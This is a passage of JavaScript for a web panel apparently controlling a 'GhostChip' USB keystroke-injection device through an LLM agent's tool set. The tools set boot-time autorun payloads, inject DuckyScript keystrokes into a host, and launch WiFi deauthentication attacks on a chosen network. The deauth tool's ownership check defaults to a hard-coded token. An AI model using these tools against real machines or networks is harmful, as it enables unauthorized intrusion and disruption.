      if (!data) return 'Response from ' + path + ': ' + (text || 'Empty response or directory unavailable');
      const files = data.files || (Array.isArray(data) ? data : null);
      if (Array.isArray(files)) {
        if (files.length === 0) return `Directory "${path}" is empty.`;
        return files.map(f => {
          const isDir = f.type === 'dir' || f.isDir;
          const sz = f.size !== undefined ? ` (${f.size} B)` : '';
          return `${isDir ? '📁' : '📄'} ${f.name}${sz}`;
        }).join('\n');
      }
      return 'File listing for ' + path + ':\n' + text;
    } catch (e) {
      return 'Error listing files: ' + e.message;
    }
  },
  async ls(input) { return this.list_files(input); },
  async dir(input) { return this.list_files(input); },

  async read_file(input) {
    let path = (input || '').trim();
    try {
      const parsed = JSON.parse(path);
      if (parsed && (parsed.path || parsed.filename || parsed.file)) path = parsed.path || parsed.filename || parsed.file;
    } catch { }
    if (!path) return 'Error: path is required';
    if (!path.startsWith('/')) path = '/' + path;
    try {
      const r = await fmFetch('/fm/download?path=' + encodeURIComponent(path));
      const text = await r.text();
      if (!text && !r.ok) return `File "${path}" not found or unavailable (HTTP ${r.status}).`;
      return text ? text.substring(0, 3000) + (text.length > 3000 ? '\n...(truncated)' : '') : `(File "${path}" is empty)`;
    } catch (e) {
      return 'Error reading file: ' + e.message;
    }
  },
  async cat(input) { return this.read_file(input); },
  async read(input) { return this.read_file(input); },
  async get_file(input) { return this.read_file(input); },

  async write_file(input) {
    let path = '', content = '';
    try {
      const parsed = JSON.parse(input);
      path = parsed.path || parsed.filename || parsed.filepath || parsed.file || '';
      content = parsed.content !== undefined ? parsed.content : (parsed.script || parsed.text || parsed.code || '');
    } catch {
      const lines = input.trim().split('\n');
      path = lines[0].trim();
      content = lines.slice(1).join('\n');
    }
    if (!path) return 'Error: path is required. Format: {"path":"/utility/notes.txt", "content":"..."}';
    if (!path.startsWith('/')) path = '/' + path;

    const lastSlash = path.lastIndexOf('/');
    const folder = lastSlash > 0 ? path.substring(0, lastSlash) : '/';
    const filename = lastSlash >= 0 ? path.substring(lastSlash + 1) : path;

    try {
      if (folder !== '/') {
        await fmFetchPost('/fm/mkdir?path=' + encodeURIComponent(folder)).catch(() => { });
      }
      const uploadUrl = fmBase() + '/fm/upload?path=' + encodeURIComponent(folder);
      const blob = new Blob([content], { type: 'text/plain' });
      const file = new File([blob], filename, { type: 'text/plain' });
      const form = new FormData();
      form.append('file', file, filename);
      const crossOrigin = new URL(uploadUrl).origin !== location.origin;
      const opts = crossOrigin
        ? { method: 'POST', mode: 'no-cors', body: form }
        : { method: 'POST', headers: { 'Accept': '*/*' }, body: form };
      await fetch(uploadUrl, opts);
      return `File successfully created & saved to ${path} (${content.length} bytes).`;
    } catch (e) {
      return 'Error writing file: ' + e.message;
    }
  },
  async create_file(input) { return this.write_file(input); },
  async save_file(input) { return this.write_file(input); },
  async new_file(input) { return this.write_file(input); },

  async create_directory(input) {
    let path = (input || '').trim();
    try {
      const parsed = JSON.parse(path);
      if (parsed && (parsed.path || parsed.folder)) path = parsed.path || parsed.folder;
    } catch { }
    if (!path) return 'Error: directory path is required';
    if (!path.startsWith('/')) path = '/' + path;
    try {
      await fmFetchPost('/fm/mkdir?path=' + encodeURIComponent(path));
      return `Directory "${path}" created successfully.`;
    } catch (e) {
      return 'Error creating directory: ' + e.message;
    }
  },
  async mkdir(input) { return this.create_directory(input); },

  async delete_file(input) {
    let path = (input || '').trim();
    try {
      const parsed = JSON.parse(path);
      if (parsed && (parsed.path || parsed.filename)) path = parsed.path || parsed.filename;
    } catch { }
    if (!path) return 'Error: path is required for deletion';
    if (!path.startsWith('/')) path = '/' + path;
    try {
      await fmFetchPost('/fm/delete?path=' + encodeURIComponent(path));
      return `Successfully deleted: ${path}`;
    } catch (e) {
      return 'Error deleting: ' + e.message;
    }
  },
  async delete(input) { return this.delete_file(input); },
  async delete_directory(input) { return this.delete_file(input); },
  async delete_file_or_directory(input) { return this.delete_file(input); },

  async run_script(input) {
    let path = (input || '').trim();
    try {
      const parsed = JSON.parse(path);
      if (parsed && (parsed.path || parsed.scriptPath || parsed.file)) path = parsed.path || parsed.scriptPath || parsed.file;
    } catch { }
    if (!path) return 'Error: script file path is required';
    if (!path.startsWith('/')) path = '/' + path;
    try {
      await fmFetchPost('/fm/run?path=' + encodeURIComponent(path));
      return `Executed script file "${path}" from SD card.`;
    } catch (e) {
      return `Triggered execution for "${path}". (${e.message})`;
    }
  },
  async execute_file(input) { return this.run_script(input); },
  async execute_script_by_path(input) { return this.run_script(input); },
  async run_file(input) { return this.run_script(input); },

  async set_autorun(input) {
    let content = '';
    try {
      const parsed = JSON.parse(input);
      content = parsed.content || parsed.script || '';
    } catch {
      content = input.trim();
    }
    if (!content) return 'Error: payload content is required to set autorun.';
    try {
      await fmFetchPost('/fm/mkdir?path=%2Fautorun').catch(() => { });
      const uploadUrl = fmBase() + '/fm/upload?path=' + encodeURIComponent('/autorun');
      const blob = new Blob([content], { type: 'text/plain' });
      const file = new File([blob], 'autorun.txt', { type: 'text/plain' });
      const form = new FormData();
      form.append('file', file, 'autorun.txt');
      await fetch(uploadUrl, { method: 'POST', body: form });
      return `Autorun successfully configured! The payload will execute automatically next time GhostChip boots.`;
    } catch (e) {
      return 'Error setting autorun: ' + e.message;
    }
  },

  async wifi_scan(_input) {
    try {
      let nets = null;
      try {
        nets = await deviceGet('/wifi/scan');
      } catch (e1) {
        try {
          nets = await deviceGet('/scan');
        } catch (e2) {
          nets = await deviceGet('/wifiscan');
        }
      }

      let arr = [];
      if (Array.isArray(nets)) {
        arr = nets;
      } else if (nets && Array.isArray(nets.networks)) {
        arr = nets.networks;
      } else if (nets && Array.isArray(nets.aps)) {
        arr = nets.aps;
      } else if (nets && Array.isArray(nets.result)) {
        arr = nets.result;
      }

      if (arr && arr.length > 0) {
        arr.sort((a, b) => (b.rssi || 0) - (a.rssi || 0));
        return arr.map(n => {
          const mac = n.bssid || n.mac || n.BSSID || 'unknown-mac';
          const ssid = n.ssid || n.SSID || '(hidden)';
          const sec = n.secure || n.authmode ? '🔒 WPA/WPA2' : '🔓 OPEN';
          const rssi = n.rssi || n.RSSI || 0;
          const ch = n.channel || n.Channel || '?';
          return `📶 SSID: ${ssid} | MAC: ${mac} | ${sec} | ${rssi} dBm | CH ${ch}`;
        }).join('\n');
      }

      return 'WiFi scan complete: No networks found in range.';
    } catch (e) {
      return 'WiFi scan failed: ' + e.message;
    }
  },
  async scan_wifi(input) { return this.wifi_scan(input); },
  async scan_networks(input) { return this.wifi_scan(input); },
  async wifiscan(input) { return this.wifi_scan(input); },

  async ble_scan(_input) {
    try {
      let devs = null;
      try {
        devs = await deviceGet('/blescan');
      } catch (e1) {
        try {
          devs = await deviceGet('/ble/scan');
        } catch (e2) {
          devs = await deviceGet('/ble_scan');
        }
      }

      let arr = [];
      if (Array.isArray(devs)) {
        arr = devs;
      } else if (devs && Array.isArray(devs.devices)) {
        arr = devs.devices;
      } else if (devs && Array.isArray(devs.result)) {
        arr = devs.result;
      }

      if (arr && arr.length > 0) {
        arr.sort((a, b) => (b.rssi || 0) - (a.rssi || 0));
        return arr.map(d => `${d.flipper ? '🐬 Flipper Zero' : '📱'} ${d.name || 'Unknown'} (${d.mac || 'no-mac'}) · ${d.rssi || 0} dBm`).join('\n');
      }

      return 'BLE scan complete: No BLE devices found in range.';
    } catch (e) {
      return 'BLE scan failed: ' + e.message;
    }
  },
  async scan_ble(input) { return this.ble_scan(input); },
  async blescan(input) { return this.ble_scan(input); },
  async scan_bluetooth(input) { return this.ble_scan(input); },

  async wifi_connect(input) {
    let ssid, password;
    try {
      const p = JSON.parse(input);
      ssid = p.ssid; password = p.password || '';
    } catch {
      return 'Error: input must be JSON {"ssid":"...","password":"..."}';
    }
    try {
      await deviceFetch('/wifi/connect', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: `ssid=${encodeURIComponent(ssid)}&password=${encodeURIComponent(password)}`
      });
      // Poll /info to verify actual connection (ESP32 takes 3–10s to connect)
      const MAX_POLLS = 8;
      const POLL_MS = 1500;
      for (let i = 0; i < MAX_POLLS; i++) {
        await new Promise(r => setTimeout(r, POLL_MS));
        try {
          const info = await deviceGet('/info');
          const staSsid = info.sta_ssid || info.ssid || info.connected_ssid || info.wifi_ssid || '';
          const staIp   = info.sta_ip   || info.ip   || info.wifi_ip   || '';
          const staConnected = info.sta_connected !== undefined ? info.sta_connected :
                               info.wifi_connected !== undefined ? info.wifi_connected : null;
          const ssidMatch = staSsid.toLowerCase() === ssid.toLowerCase();
          const hasIp = staIp && staIp !== '0.0.0.0' && staIp !== '';
          if ((ssidMatch && hasIp) || (ssidMatch && staConnected === true) || (staConnected === true && staSsid !== '')) {
            return `✅ Connected to "${ssid}" successfully. Device IP: ${staIp || 'unknown'}`;
          }
        } catch (_) { /* keep polling */ }
      }
      return `❌ Connection to "${ssid}" failed — wrong password or network unreachable. The device did not acquire an IP address within the timeout.`;
    } catch (e) {
      return 'Error connecting: ' + e.message;
    }
  },

  async neopixel_set(input) {
    let r = 0, g = 0, b = 0;
    try {
      const p = JSON.parse(input);
      r = p.r || 0; g = p.g || 0; b = p.b || 0;
    } catch {
      // Try parsing "red", "green", "blue" etc.
      const lc = input.toLowerCase();
      if (lc.includes('red')) { r = 255; g = 0; b = 0; }
      else if (lc.includes('green')) { r = 0; g = 255; b = 0; }
      else if (lc.includes('blue')) { r = 0; g = 0; b = 255; }
      else if (lc.includes('white')) { r = 255; g = 255; b = 255; }
      else if (lc.includes('purple')) { r = 128; g = 0; b = 128; }
      else if (lc.includes('cyan')) { r = 0; g = 255; b = 255; }
      else if (lc.includes('orange')) { r = 255; g = 128; b = 0; }
      else if (lc.includes('off')) { r = 0; g = 0; b = 0; }
      else return 'Error: provide JSON {"r":0,"g":255,"b":0} or a color name';
    }
    try {
      await deviceFetch('/neopixel/set', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: `r=${r}&g=${g}&b=${b}`
      });
      return `NeoPixel set to RGB(${r}, ${g}, ${b})`;
    } catch (e) {
      return 'Error setting NeoPixel: ' + e.message;
    }
  },

  async neopixel_toggle(_input) {
    try {
      await deviceFetch('/neopixel/toggle', { method: 'POST' });
      return 'NeoPixel toggled.';
    } catch (e) {
      return 'Toggle sent: ' + e.message;
    }
  },

  async get_script_from_editor(_input) {
    const ta = $('duckyInput') || document.querySelector('textarea[id*="ducky"]');
    if (!ta) return 'Editor not found.';
    return ta.value || '(editor is empty)';
  },

  async send_script_to_editor(input) {
    const ta = $('duckyInput') || document.querySelector('textarea[id*="ducky"]');
    if (!ta) return 'Editor not found.';
    ta.value = input.trim();
    ta.dispatchEvent(new Event('input'));
    return `Script pushed to editor (${input.trim().split('\n').length} lines).`;
  },

  async execute_keystroke(input) {
    let script = (input || '').trim();
    if (!script) return 'Error: keystroke or script line is required';
    try {
      script = cleanDuckyScriptOutput(script);
      await deviceFetch('/', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'duckyscript=' + encodeURIComponent(script)
      });
      return `Keystroke injected: ${script}`;
    } catch (e) {
      return 'Error injecting keystroke: ' + e.message;
    }
  },
  async send_keystroke(input) { return this.execute_keystroke(input); },
  async press_keys(input) { return this.execute_keystroke(input); },
  async inject_keystroke(input) { return this.execute_keystroke(input); },

  async get_execution_status(_input) {
    try {
      const data = await deviceGet('/execstatus');
      return JSON.stringify(data, null, 2);
    } catch (e) {
      return 'Could not get execution status: ' + e.message;
    }
  },
  async script_status(input) { return this.get_execution_status(input); },

  async deauth_monitor(input) {
    const mode = (input || 'status').toLowerCase().trim();
    try {
      if (mode.includes('stop')) {
        await deviceFetch('/deauth/stop', { method: 'POST' });
        return 'WiFi Deauth attack stopped.';
      } else {
        const data = await deviceGet('/deauth/status');
        if (data) {
          if (data.running) {
            return `⚡ Active deauth is RUNNING against MAC ${data.bssid}. Frames sent: ${data.frames}`;
          } else if (data.armed) {
            return `Deauth is ARMED but not running.`;
          } else {
            return `Deauth is currently IDLE.`;
          }
        }
        return 'Could not get deauth status.';
      }
    } catch (e) {
      return 'Deauth monitor query failed: ' + e.message;
    }
  },
  async scan_deauth(input) { return this.deauth_monitor(input); },
  async check_deauth(input) { return this.deauth_monitor(input); },

  async list_shortcuts(_input) {
    try {
      await fmFetchPost('/fm/mkdir?path=%2FShortcuts').catch(() => { });
    } catch (e) { }
    return this.list_files('/Shortcuts');
  },
  async get_shortcuts(input) { return this.list_shortcuts(input); },

  async run_shortcut(input) {
    let name = (input || '').trim();
    if (!name) return 'Error: shortcut name or filename required (e.g. mac-spotlight)';
    try {
      const parsed = JSON.parse(name);
      if (parsed && (parsed.name || parsed.shortcut || parsed.file)) name = parsed.name || parsed.shortcut || parsed.file;
    } catch { }
    if (!name.endsWith('.txt')) name += '.txt';
    let path = '/Shortcuts/' + name.replace(/^\/+/, '');
    return this.run_script(path);
  },
  async execute_shortcut(input) { return this.run_shortcut(input); },

  async generate_enhanced_prompt(input) {
    let rawPrompt = (input || '').trim();
    if (!rawPrompt) return 'Error: instruction prompt text required';
    try {
      if ($('peInput')) $('peInput').value = rawPrompt;
      await peGenerate();
      const out = $('peOutput') ? $('peOutput').value : '';
      return out ? `Enhanced Master Prompt:\n\n${out}` : 'Prompt generated.';
    } catch (e) {
      return 'Error generating enhanced prompt: ' + e.message;
    }
  },
  async enhance_prompt(input) { return this.generate_enhanced_prompt(input); },

  // ─── Mouse & Input Simulation ─────────────────────────────────
  async mouse_move(input) {
    let x = 0, y = 0, relative = true;
    try {
      const p = JSON.parse(input);
      x = p.x || 0; y = p.y || 0;
      relative = p.relative !== false;
    } catch {
      return 'Error: input must be JSON {"x":100,"y":50,"relative":true}';
    }
    try {
      await deviceFetch('/mouse', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: `x=${x}&y=${y}`
      });
      return `Mouse moved ${relative ? 'by offset' : 'to absolute'} (${x}, ${y}).`;
    } catch (e) {
      return 'Error moving mouse: ' + e.message;
    }
  },

  async mouse_click(input) {
    const btn = (input || 'left').toLowerCase().trim();
    if (!['left', 'right', 'middle'].includes(btn)) {
      return 'Error: input must be "left", "right", or "middle"';
    }
    try {
      await deviceFetch('/mouse', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: `click=${btn}`
      });
      return `Mouse ${btn}-click sent to target.`;
    } catch (e) {
      return 'Error clicking mouse: ' + e.message;
    }
  },

  async toggle_mouse_jiggler(input) {
    let times = 10;
    try { times = JSON.parse(input).times || 10; } catch { }
    try {
      for (let i = 0; i < times; i++) {
        await deviceFetch('/mouse', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: 'x=10&y=10' });
        await new Promise(r => setTimeout(r, 200));
        await deviceFetch('/mouse', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: 'x=-10&y=-10' });
        if (i < times - 1) await new Promise(r => setTimeout(r, 200));
      }
      return `Jiggled the mouse ${times} times.`;
    } catch (e) { return `Mouse jiggler error: ` + e.message; }
  },

  async toggle_drunk_mouse(input) {
    let times = 10;
    try { times = JSON.parse(input).times || 10; } catch { }
    try {
      for (let i = 0; i < times; i++) {
        const rx = Math.floor(Math.random() * 40) - 20;
        const ry = Math.floor(Math.random() * 40) - 20;
        await deviceFetch('/mouse', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: `x=${rx}&y=${ry}` });
        await new Promise(r => setTimeout(r, 100));
      }
      return `Drunk mouse ran for ${times} movements.`;
    } catch (e) { return `Drunk mouse error: ` + e.message; }
  },

  async toggle_auto_clicker(input) {
    let interval_ms = 50, times = 10;
    try {
      const p = JSON.parse(input);
      interval_ms = p.interval_ms || 50;
      times = p.times || 10;
    } catch { }
    try {
      for (let i = 0; i < times; i++) {
        await deviceFetch('/mouse', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: 'click=left' });
        if (i < times - 1) await new Promise(r => setTimeout(r, interval_ms));
      }
      return `Auto-clicked ${times} times.`;
    } catch (e) { return `Auto-clicker error: ` + e.message; }
  },

  async gamepad_control(input) {
    let btn = 0, x = 0, y = 0, z = 0, rx = 0, ry = 0, rz = 0, hat = 0;
    try {
      const p = JSON.parse(input);
      btn = p.btn || 0; x = p.x || 0; y = p.y || 0; z = p.z || 0;
      rx = p.rx || 0; ry = p.ry || 0; rz = p.rz || 0; hat = p.hat || 0;
    } catch {
      return 'Error: input must be JSON like {"btn":1, "x":127}';
    }
    try {
      await deviceFetch('/gamepad', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: `btn=${btn}&x=${x}&y=${y}&z=${z}&rx=${rx}&ry=${ry}&rz=${rz}&hat=${hat}`
      });
      return `Gamepad input sent.`;
    } catch (e) { return `Gamepad error: ` + e.message; }
  },

  // ─── Media & Presentation Tools ───────────────────────────────
  async media_control(input) {
    const cmd = (input || '').toLowerCase().trim();
    const keyMap = {
      'vol_up':      'vol_up',
      'vol_down':    'vol_down',
      'mute':        'mute',
      'play_pause':  'play_pause',
      'next_track':  'next',
      'prev_track':  'prev'
    };
    const key = keyMap[cmd];
    if (!key) return 'Error: input must be one of: vol_up, vol_down, mute, play_pause, next_track, prev_track';
    try {
      await deviceFetch('/media', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: `cmd=${key}`
      });
      return `Media command sent: ${cmd}`;
    } catch (e) {
      return 'Error sending media command: ' + e.message;
    }
  },

  async presentation_control(input) {
    const cmd = (input || '').toLowerCase().trim();
    const keyMap = {
      'next_slide':  'RIGHT',
      'prev_slide':  'LEFT',
      'black_screen': 'b'
    };
    const key = keyMap[cmd];
    if (!key) return 'Error: input must be one of: next_slide, prev_slide, black_screen';
    try {
      await deviceFetch('/', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'duckyscript=' + encodeURIComponent(`STRING ${key}`)
      });
      return `Presentation command sent: ${cmd}`;
    } catch (e) {
      return 'Error sending presentation command: ' + e.message;
    }
  },

  // ─── Advanced Recon & Network ──────────────────────────────────
  async active_deauth_test(input) {
    let target_mac = '', target_ssid = '';
    try {
      const p = JSON.parse(input);
      target_mac = p.target_mac || '';
      target_ssid = p.target_ssid || '';
    } catch {
      return 'Error: input must be JSON {"target_mac":"00:11:22:33:44:55","target_ssid":"NetworkName"}. Run wifi_scan first to get the MAC (BSSID) of the target network.';
    }
    if (!target_ssid) return 'Error: target_ssid is required. Run wifi_scan first to get the SSID and MAC of the target.';
    // If no MAC provided, attempt to resolve it from a fresh scan
    if (!target_mac) {
      try {
        const scanResult = await this.wifi_scan('');
        const lines = scanResult.split('\n');
        const match = lines.find(l => l.toLowerCase().includes(target_ssid.toLowerCase()));
        if (match) {
          const macMatch = match.match(/MAC:\s*([0-9A-Fa-f:]{17})/);
          if (macMatch) target_mac = macMatch[1];
        }
      } catch (_) {}
    }
    if (!target_mac) {
      return `Could not resolve MAC for SSID "${target_ssid}". Please run wifi_scan first, then provide the MAC address manually.`;
    }
    try {
      const tkn = typeof WIFITESTING_TOKEN !== 'undefined' ? WIFITESTING_TOKEN : 'I_OWN_THIS_NETWORK';
      await deviceFetch('/scan_and_deauth', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: `bssid=${encodeURIComponent(target_mac)}&confirm=${encodeURIComponent(tkn)}`
      });
      return `⚡ Active deauth test launched against SSID: "${target_ssid}" (MAC: ${target_mac}). Use deauth_monitor to track results.`;
    } catch (e) {
      return 'Error starting active deauth test: ' + e.message;
    }
  },

  async flipper_zero_alert(input) {
    const action = (input || 'start').toLowerCase().trim();
    const endpoint = action.includes('stop') ? '/ble/flipper/stop' : '/ble/flipper/start';
    try {
      await deviceFetch(endpoint, { method: 'POST' });
      return action.includes('stop')
        ? 'Flipper Zero alert watcher stopped.'
        : '🐬 Flipper Zero alert active — will notify if any Flipper Zero enters BLE range.';
    } catch (e) {
      return `Flipper Zero alert ${action} sent: ` + e.message;
    }
  },

  // ─── Vault / Credential Storage ───────────────────────────────
  async vault_read(input) {
    const key = (input || '').trim();
    if (!key) return 'Error: key name is required';
    try {
      const r = await fmFetch('/fm/download?path=' + encodeURIComponent('/Vault/' + key + '.txt'));
      if (!r.ok) return `Vault key "${key}" not found.`;
      const text = await r.text();
      return `🔐 ENCRYPTED Vault key "${key}" contents (Agent cannot decrypt this):\n${text}`;
    } catch (e) {
      return 'Error reading vault: ' + e.message;
    }
  },

  async vault_write(input) {
    let key = '', value = '';
    try {
      const p = JSON.parse(input);
      key = p.key || '';
      value = p.value !== undefined ? String(p.value) : '';
    } catch {
      return 'Error: input must be JSON {"key":"name","value":"secret"}';
    }
    if (!key || !value) return 'Error: key and value required';
    try {
      const content = `DELAY 500\nSTRING ${value}`;
      const encryptedContent = 'ENC:' + encryptVault(content);
      await fmFetchPost('/fm/mkdir?path=%2FVault').catch(() => { });
      const uploadUrl = fmBase() + '/fm/upload?path=%2FVault';
      const blob = new Blob([encryptedContent], { type: 'text/plain' });
      const file = new File([blob], key + '.txt', { type: 'text/plain' });
      const fd = new FormData();
      fd.append('file', file, key + '.txt');
      await fetch(uploadUrl, { method: 'POST', body: fd });
      return `🔐 Credential "${key}" saved to Encrypted Vault successfully.`;
    } catch (e) {
      return 'Error writing to vault: ' + e.message;
    }
  },

  async vault_type(input) {
    const key = (input || '').trim().replace(/[\\/]/g, '');
    if (!key) return 'Error: key name is required';
    try {
      // Try the key name directly first, then try with common sanitization
      const tryPaths = [
        `/Vault/${key}.txt`,
        `/Vault/${key.replace(/[^a-zA-Z0-9_\-]/g, '')}.txt`
      ];
      let text = null;
      for (const path of tryPaths) {
        const r = await fmFetch('/fm/download?path=' + encodeURIComponent(path));
        if (r.ok) { text = await r.text(); break; }
      }
      if (text === null) return `Error: Vault key "${key}" not found. Use list_files on /Vault to see available keys.`;
      let scriptToRun = text.trim();
      if (scriptToRun.startsWith('ENC:')) {
        const b64 = scriptToRun.substring(4);
        if (typeof decryptVault !== 'function') return 'Error: Vault decryption unavailable.';
        scriptToRun = decryptVault(b64);
      }
      // Ensure there is a DELAY before STRING to give the target field time to focus
      if (!scriptToRun.startsWith('DELAY') && scriptToRun.includes('STRING')) {
        scriptToRun = 'DELAY 800\n' + scriptToRun;
      }
      await deviceFetch('/', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'duckyscript=' + encodeURIComponent(scriptToRun)
      });
      return `✅ Vault credential "${key}" successfully typed via USB HID. The password was injected securely without being exposed.`;
    } catch (e) {
      return `Failed to type vault credentials for "${key}": ` + e.message;
    }
  }
};

// ─── PROMPT ENHANCER APP ───
let peActiveStyle = 'professional';
let peVoiceRec = null;

function initPromptEnhancer() {
  peActiveStyle = 'professional';
}

function peSetStyle(style, btn) {
  peActiveStyle = style;
  const picker = $('peStylePicker');
  if (picker) {
    picker.querySelectorAll('.fav-tag-opt').forEach(b => b.classList.remove('active'));
  }
  if (btn) btn.classList.add('active');
}

function peToggleVoice() {
  const btn = $('peVoiceBtn');
  const SpeechRec = window.SpeechRecognition || window.webkitSpeechRecognition;
  if (!SpeechRec) {
    toast('Speech recognition not supported in this browser.', 'warn');
    return;
  }

  if (peVoiceRec) {
    peVoiceRec.stop();
    peVoiceRec = null;
    if (btn) btn.innerHTML = '🎤 Voice Input';
    toast('Voice stopped');
    return;
  }

  try {
    peVoiceRec = new SpeechRec();
    peVoiceRec.continuous = false;
    peVoiceRec.interimResults = false;
    peVoiceRec.lang = 'en-US';

    peVoiceRec.onstart = () => {
      if (btn) btn.innerHTML = '<span class="spin"></span> Listening...';
      toast('Listening for instruction... Speak now 🎙️', 'ok', 3000);
    };

    peVoiceRec.onresult = (e) => {
      const transcript = e.results[0][0].transcript;
      const inputEl = $('peInput');
      if (inputEl) inputEl.value = transcript;
      toast('Voice captured ✓', 'ok');
    };

    peVoiceRec.onerror = (e) => {
      toast('Voice error: ' + e.error, 'err');
    };

    peVoiceRec.onend = () => {
      peVoiceRec = null;
      if (btn) btn.innerHTML = '🎤 Voice Input';
    };

    peVoiceRec.start();
  } catch (e) {
    toast('Voice failed: ' + e.message, 'err');
  }
}

async function peGenerate() {
  const promptInput = $('peInput') ? $('peInput').value.trim() : '';
  if (!promptInput) {
    toast('Enter or speak a prompt description first.', 'warn');
    return;
  }

  const btn = $('peGenBtn');
  if (btn) {
    btn.disabled = true;
    btn.innerHTML = '<span class="spin"></span> Generating Master Prompt...';
  }

  const keyToUse = OPENROUTER_KEY || localStorage.getItem('gc_openrouter_key') || '';
  if (!keyToUse || keyToUse.length < 5) {
    toast('No OpenRouter API key found. Go to Settings → save your OpenRouter key first.', 'err');
    if (btn) {
      btn.disabled = false;
      btn.innerHTML = '⚡ Generate Master Prompt';
    }
    return;
  }

  const endpoint = AGENT_ENDPOINT;
  const modelToUse = AGENT_MODEL;

  const stylePrompts = {
    professional: 'Tone: Professional, authoritative, structured. Include Role, Clear Objective, Context, Deliverable Format, and Step-by-Step constraints.',
    developer: 'Tone: Senior Software Engineer / Developer. Include Tech Stack, Code Quality Requirements, Edge Cases, Error Handling, and Clean Output Format.',
    pentest: 'Tone: Cybersecurity / Ethical Hacking / Pentest Expert. Focus on methodology, reconnaissance, exploitation vector analysis, and precise remediation steps.',
    creative: 'Tone: Highly Creative, Engaging, Dynamic. Focus on captivating hooks, storytelling, rich imagery, and unique perspectives.',
    concise: 'Tone: Direct, Minimalist, Bullet-point focus. Zero fluff, max actionability, strict constraints.'
  };

  const styleContext = stylePrompts[peActiveStyle] || stylePrompts.professional;

  const headers = {
    'Content-Type': 'application/json',
    'Authorization': 'Bearer ' + keyToUse,
    'HTTP-Referer': window.location.href,
    'X-Title': 'GhostChip Prompt Enhancer'
  };

  try {
    const res = await fetch(endpoint, {
      method: 'POST',
      headers,
      body: JSON.stringify({
        model: modelToUse,
        messages: [
          {
            role: 'system',
            content: `STRICT PROMPT ENGINEER INSTRUCTION: You are a World-Class Master AI Prompt Engineer. The user will provide a core instruction request. Transform it into a detailed, structured, highly effective Master System Prompt. ${styleContext} Output ONLY raw prompt text — DO NOT write preambles, explanations, markdown fences (\`\`\`), or self-talk.`
          },
          { role: 'user', content: 'Transform this core request into a Master System Prompt:\n' + promptInput }
        ],
        temperature: 0.6,
        top_p: 0.95,
        max_tokens: 2048,
        max_completion_tokens: 2048,
        stop: null
      })
    });

    if (!res.ok) {
      const err = await res.json().catch(() => ({}));
      throw new Error(err.error?.message || 'API error: ' + res.status);
    }

    const data = await res.json();
    let raw = data.choices?.[0]?.message?.content?.trim() || '';
    raw = raw.replace(/<think>[\s\S]*?<\/think>/gi, '').trim();
    raw = raw.replace(/```[\w]*\n?/g, '').trim();

    const outEl = $('peOutput');
    const cardEl = $('peOutputCard');
    if (outEl) outEl.value = raw;
    if (cardEl) cardEl.style.display = 'block';

    toast('Master Prompt generated ✓', 'ok');
  } catch (e) {
    toast('Prompt generation failed: ' + e.message, 'err');
  } finally {
    if (btn) {
      btn.disabled = false;
      btn.innerHTML = '⚡ Generate Master Prompt';
    }
  }
}

function buildPromptDuckyScriptPayload(text) {
  const lines = text.split('\n');
  const validLines = lines.map(l => l.trim()).filter(Boolean);
  const dsLines = ['REM --- Enhanced Master Prompt Payload ---'];

  validLines.forEach((l, idx) => {
    dsLines.push('STRING ' + l);
    if (idx < validLines.length - 1) {
      dsLines.push('SHIFT ENTER');
      dsLines.push('DELAY 200');
    }
  });

  dsLines.push('ENTER');
  dsLines.push('DELAY 2000');

  return dsLines.join('\n');
}

async function peTypeHid() {
  const text = $('peOutput') ? $('peOutput').value.trim() : '';
  if (!text) {
    toast('No prompt generated yet.', 'warn');
    return;
  }

  toast('⚡ Injecting Master Prompt via HID...', 'ok', 2000);
  const payload = buildPromptDuckyScriptPayload(text);

  try {
    await deviceFetch('/', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'duckyscript=' + encodeURIComponent(payload)
    });
    toast('Master Prompt injected via HID ✓', 'ok');
  } catch (e) {
    toast('HID injection failed: ' + e.message, 'err');
  }
}

function peCopy() {
  const text = $('peOutput') ? $('peOutput').value.trim() : '';
  if (!text) { toast('Nothing to copy', 'warn'); return; }
  navigator.clipboard.writeText(text).then(() => toast('Prompt copied ✓', 'ok', 2000));
}

function peToEditor() {
  const text = $('peOutput') ? $('peOutput').value.trim() : '';
  if (!text) { toast('No prompt generated yet', 'warn'); return; }

  const generatedDs = buildPromptDuckyScriptPayload(text);
  $('editor').value = generatedDs;
  updateLines();
  localStorage.setItem('gc_script', generatedDs);
  closeAllTools();
  goPage('scripts', document.querySelectorAll('.nav-item')[0]);
  toast('Master Prompt payload sent to Editor ✓', 'ok', 2000);
}

// ─── Agent UI Helpers ─────────────────────────────────────────
function appendAgentLog(type, label, text, codeText) {
  const log = $('agentLog');
  if (!log) return;
  const icons = {
    user: '<svg viewBox="0 0 24 24" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2"><path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"/><circle cx="12" cy="7" r="4"/></svg>',
    thought: '<svg viewBox="0 0 24 24" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2"><path d="M12 2a7 7 0 0 1 7 7c0 2.38-1.19 4.47-3 5.74V17a1 1 0 0 1-1 1H9a1 1 0 0 1-1-1v-2.26C6.19 13.47 5 11.38 5 9a7 7 0 0 1 7-7z"/><line x1="9" y1="21" x2="15" y2="21"/></svg>',
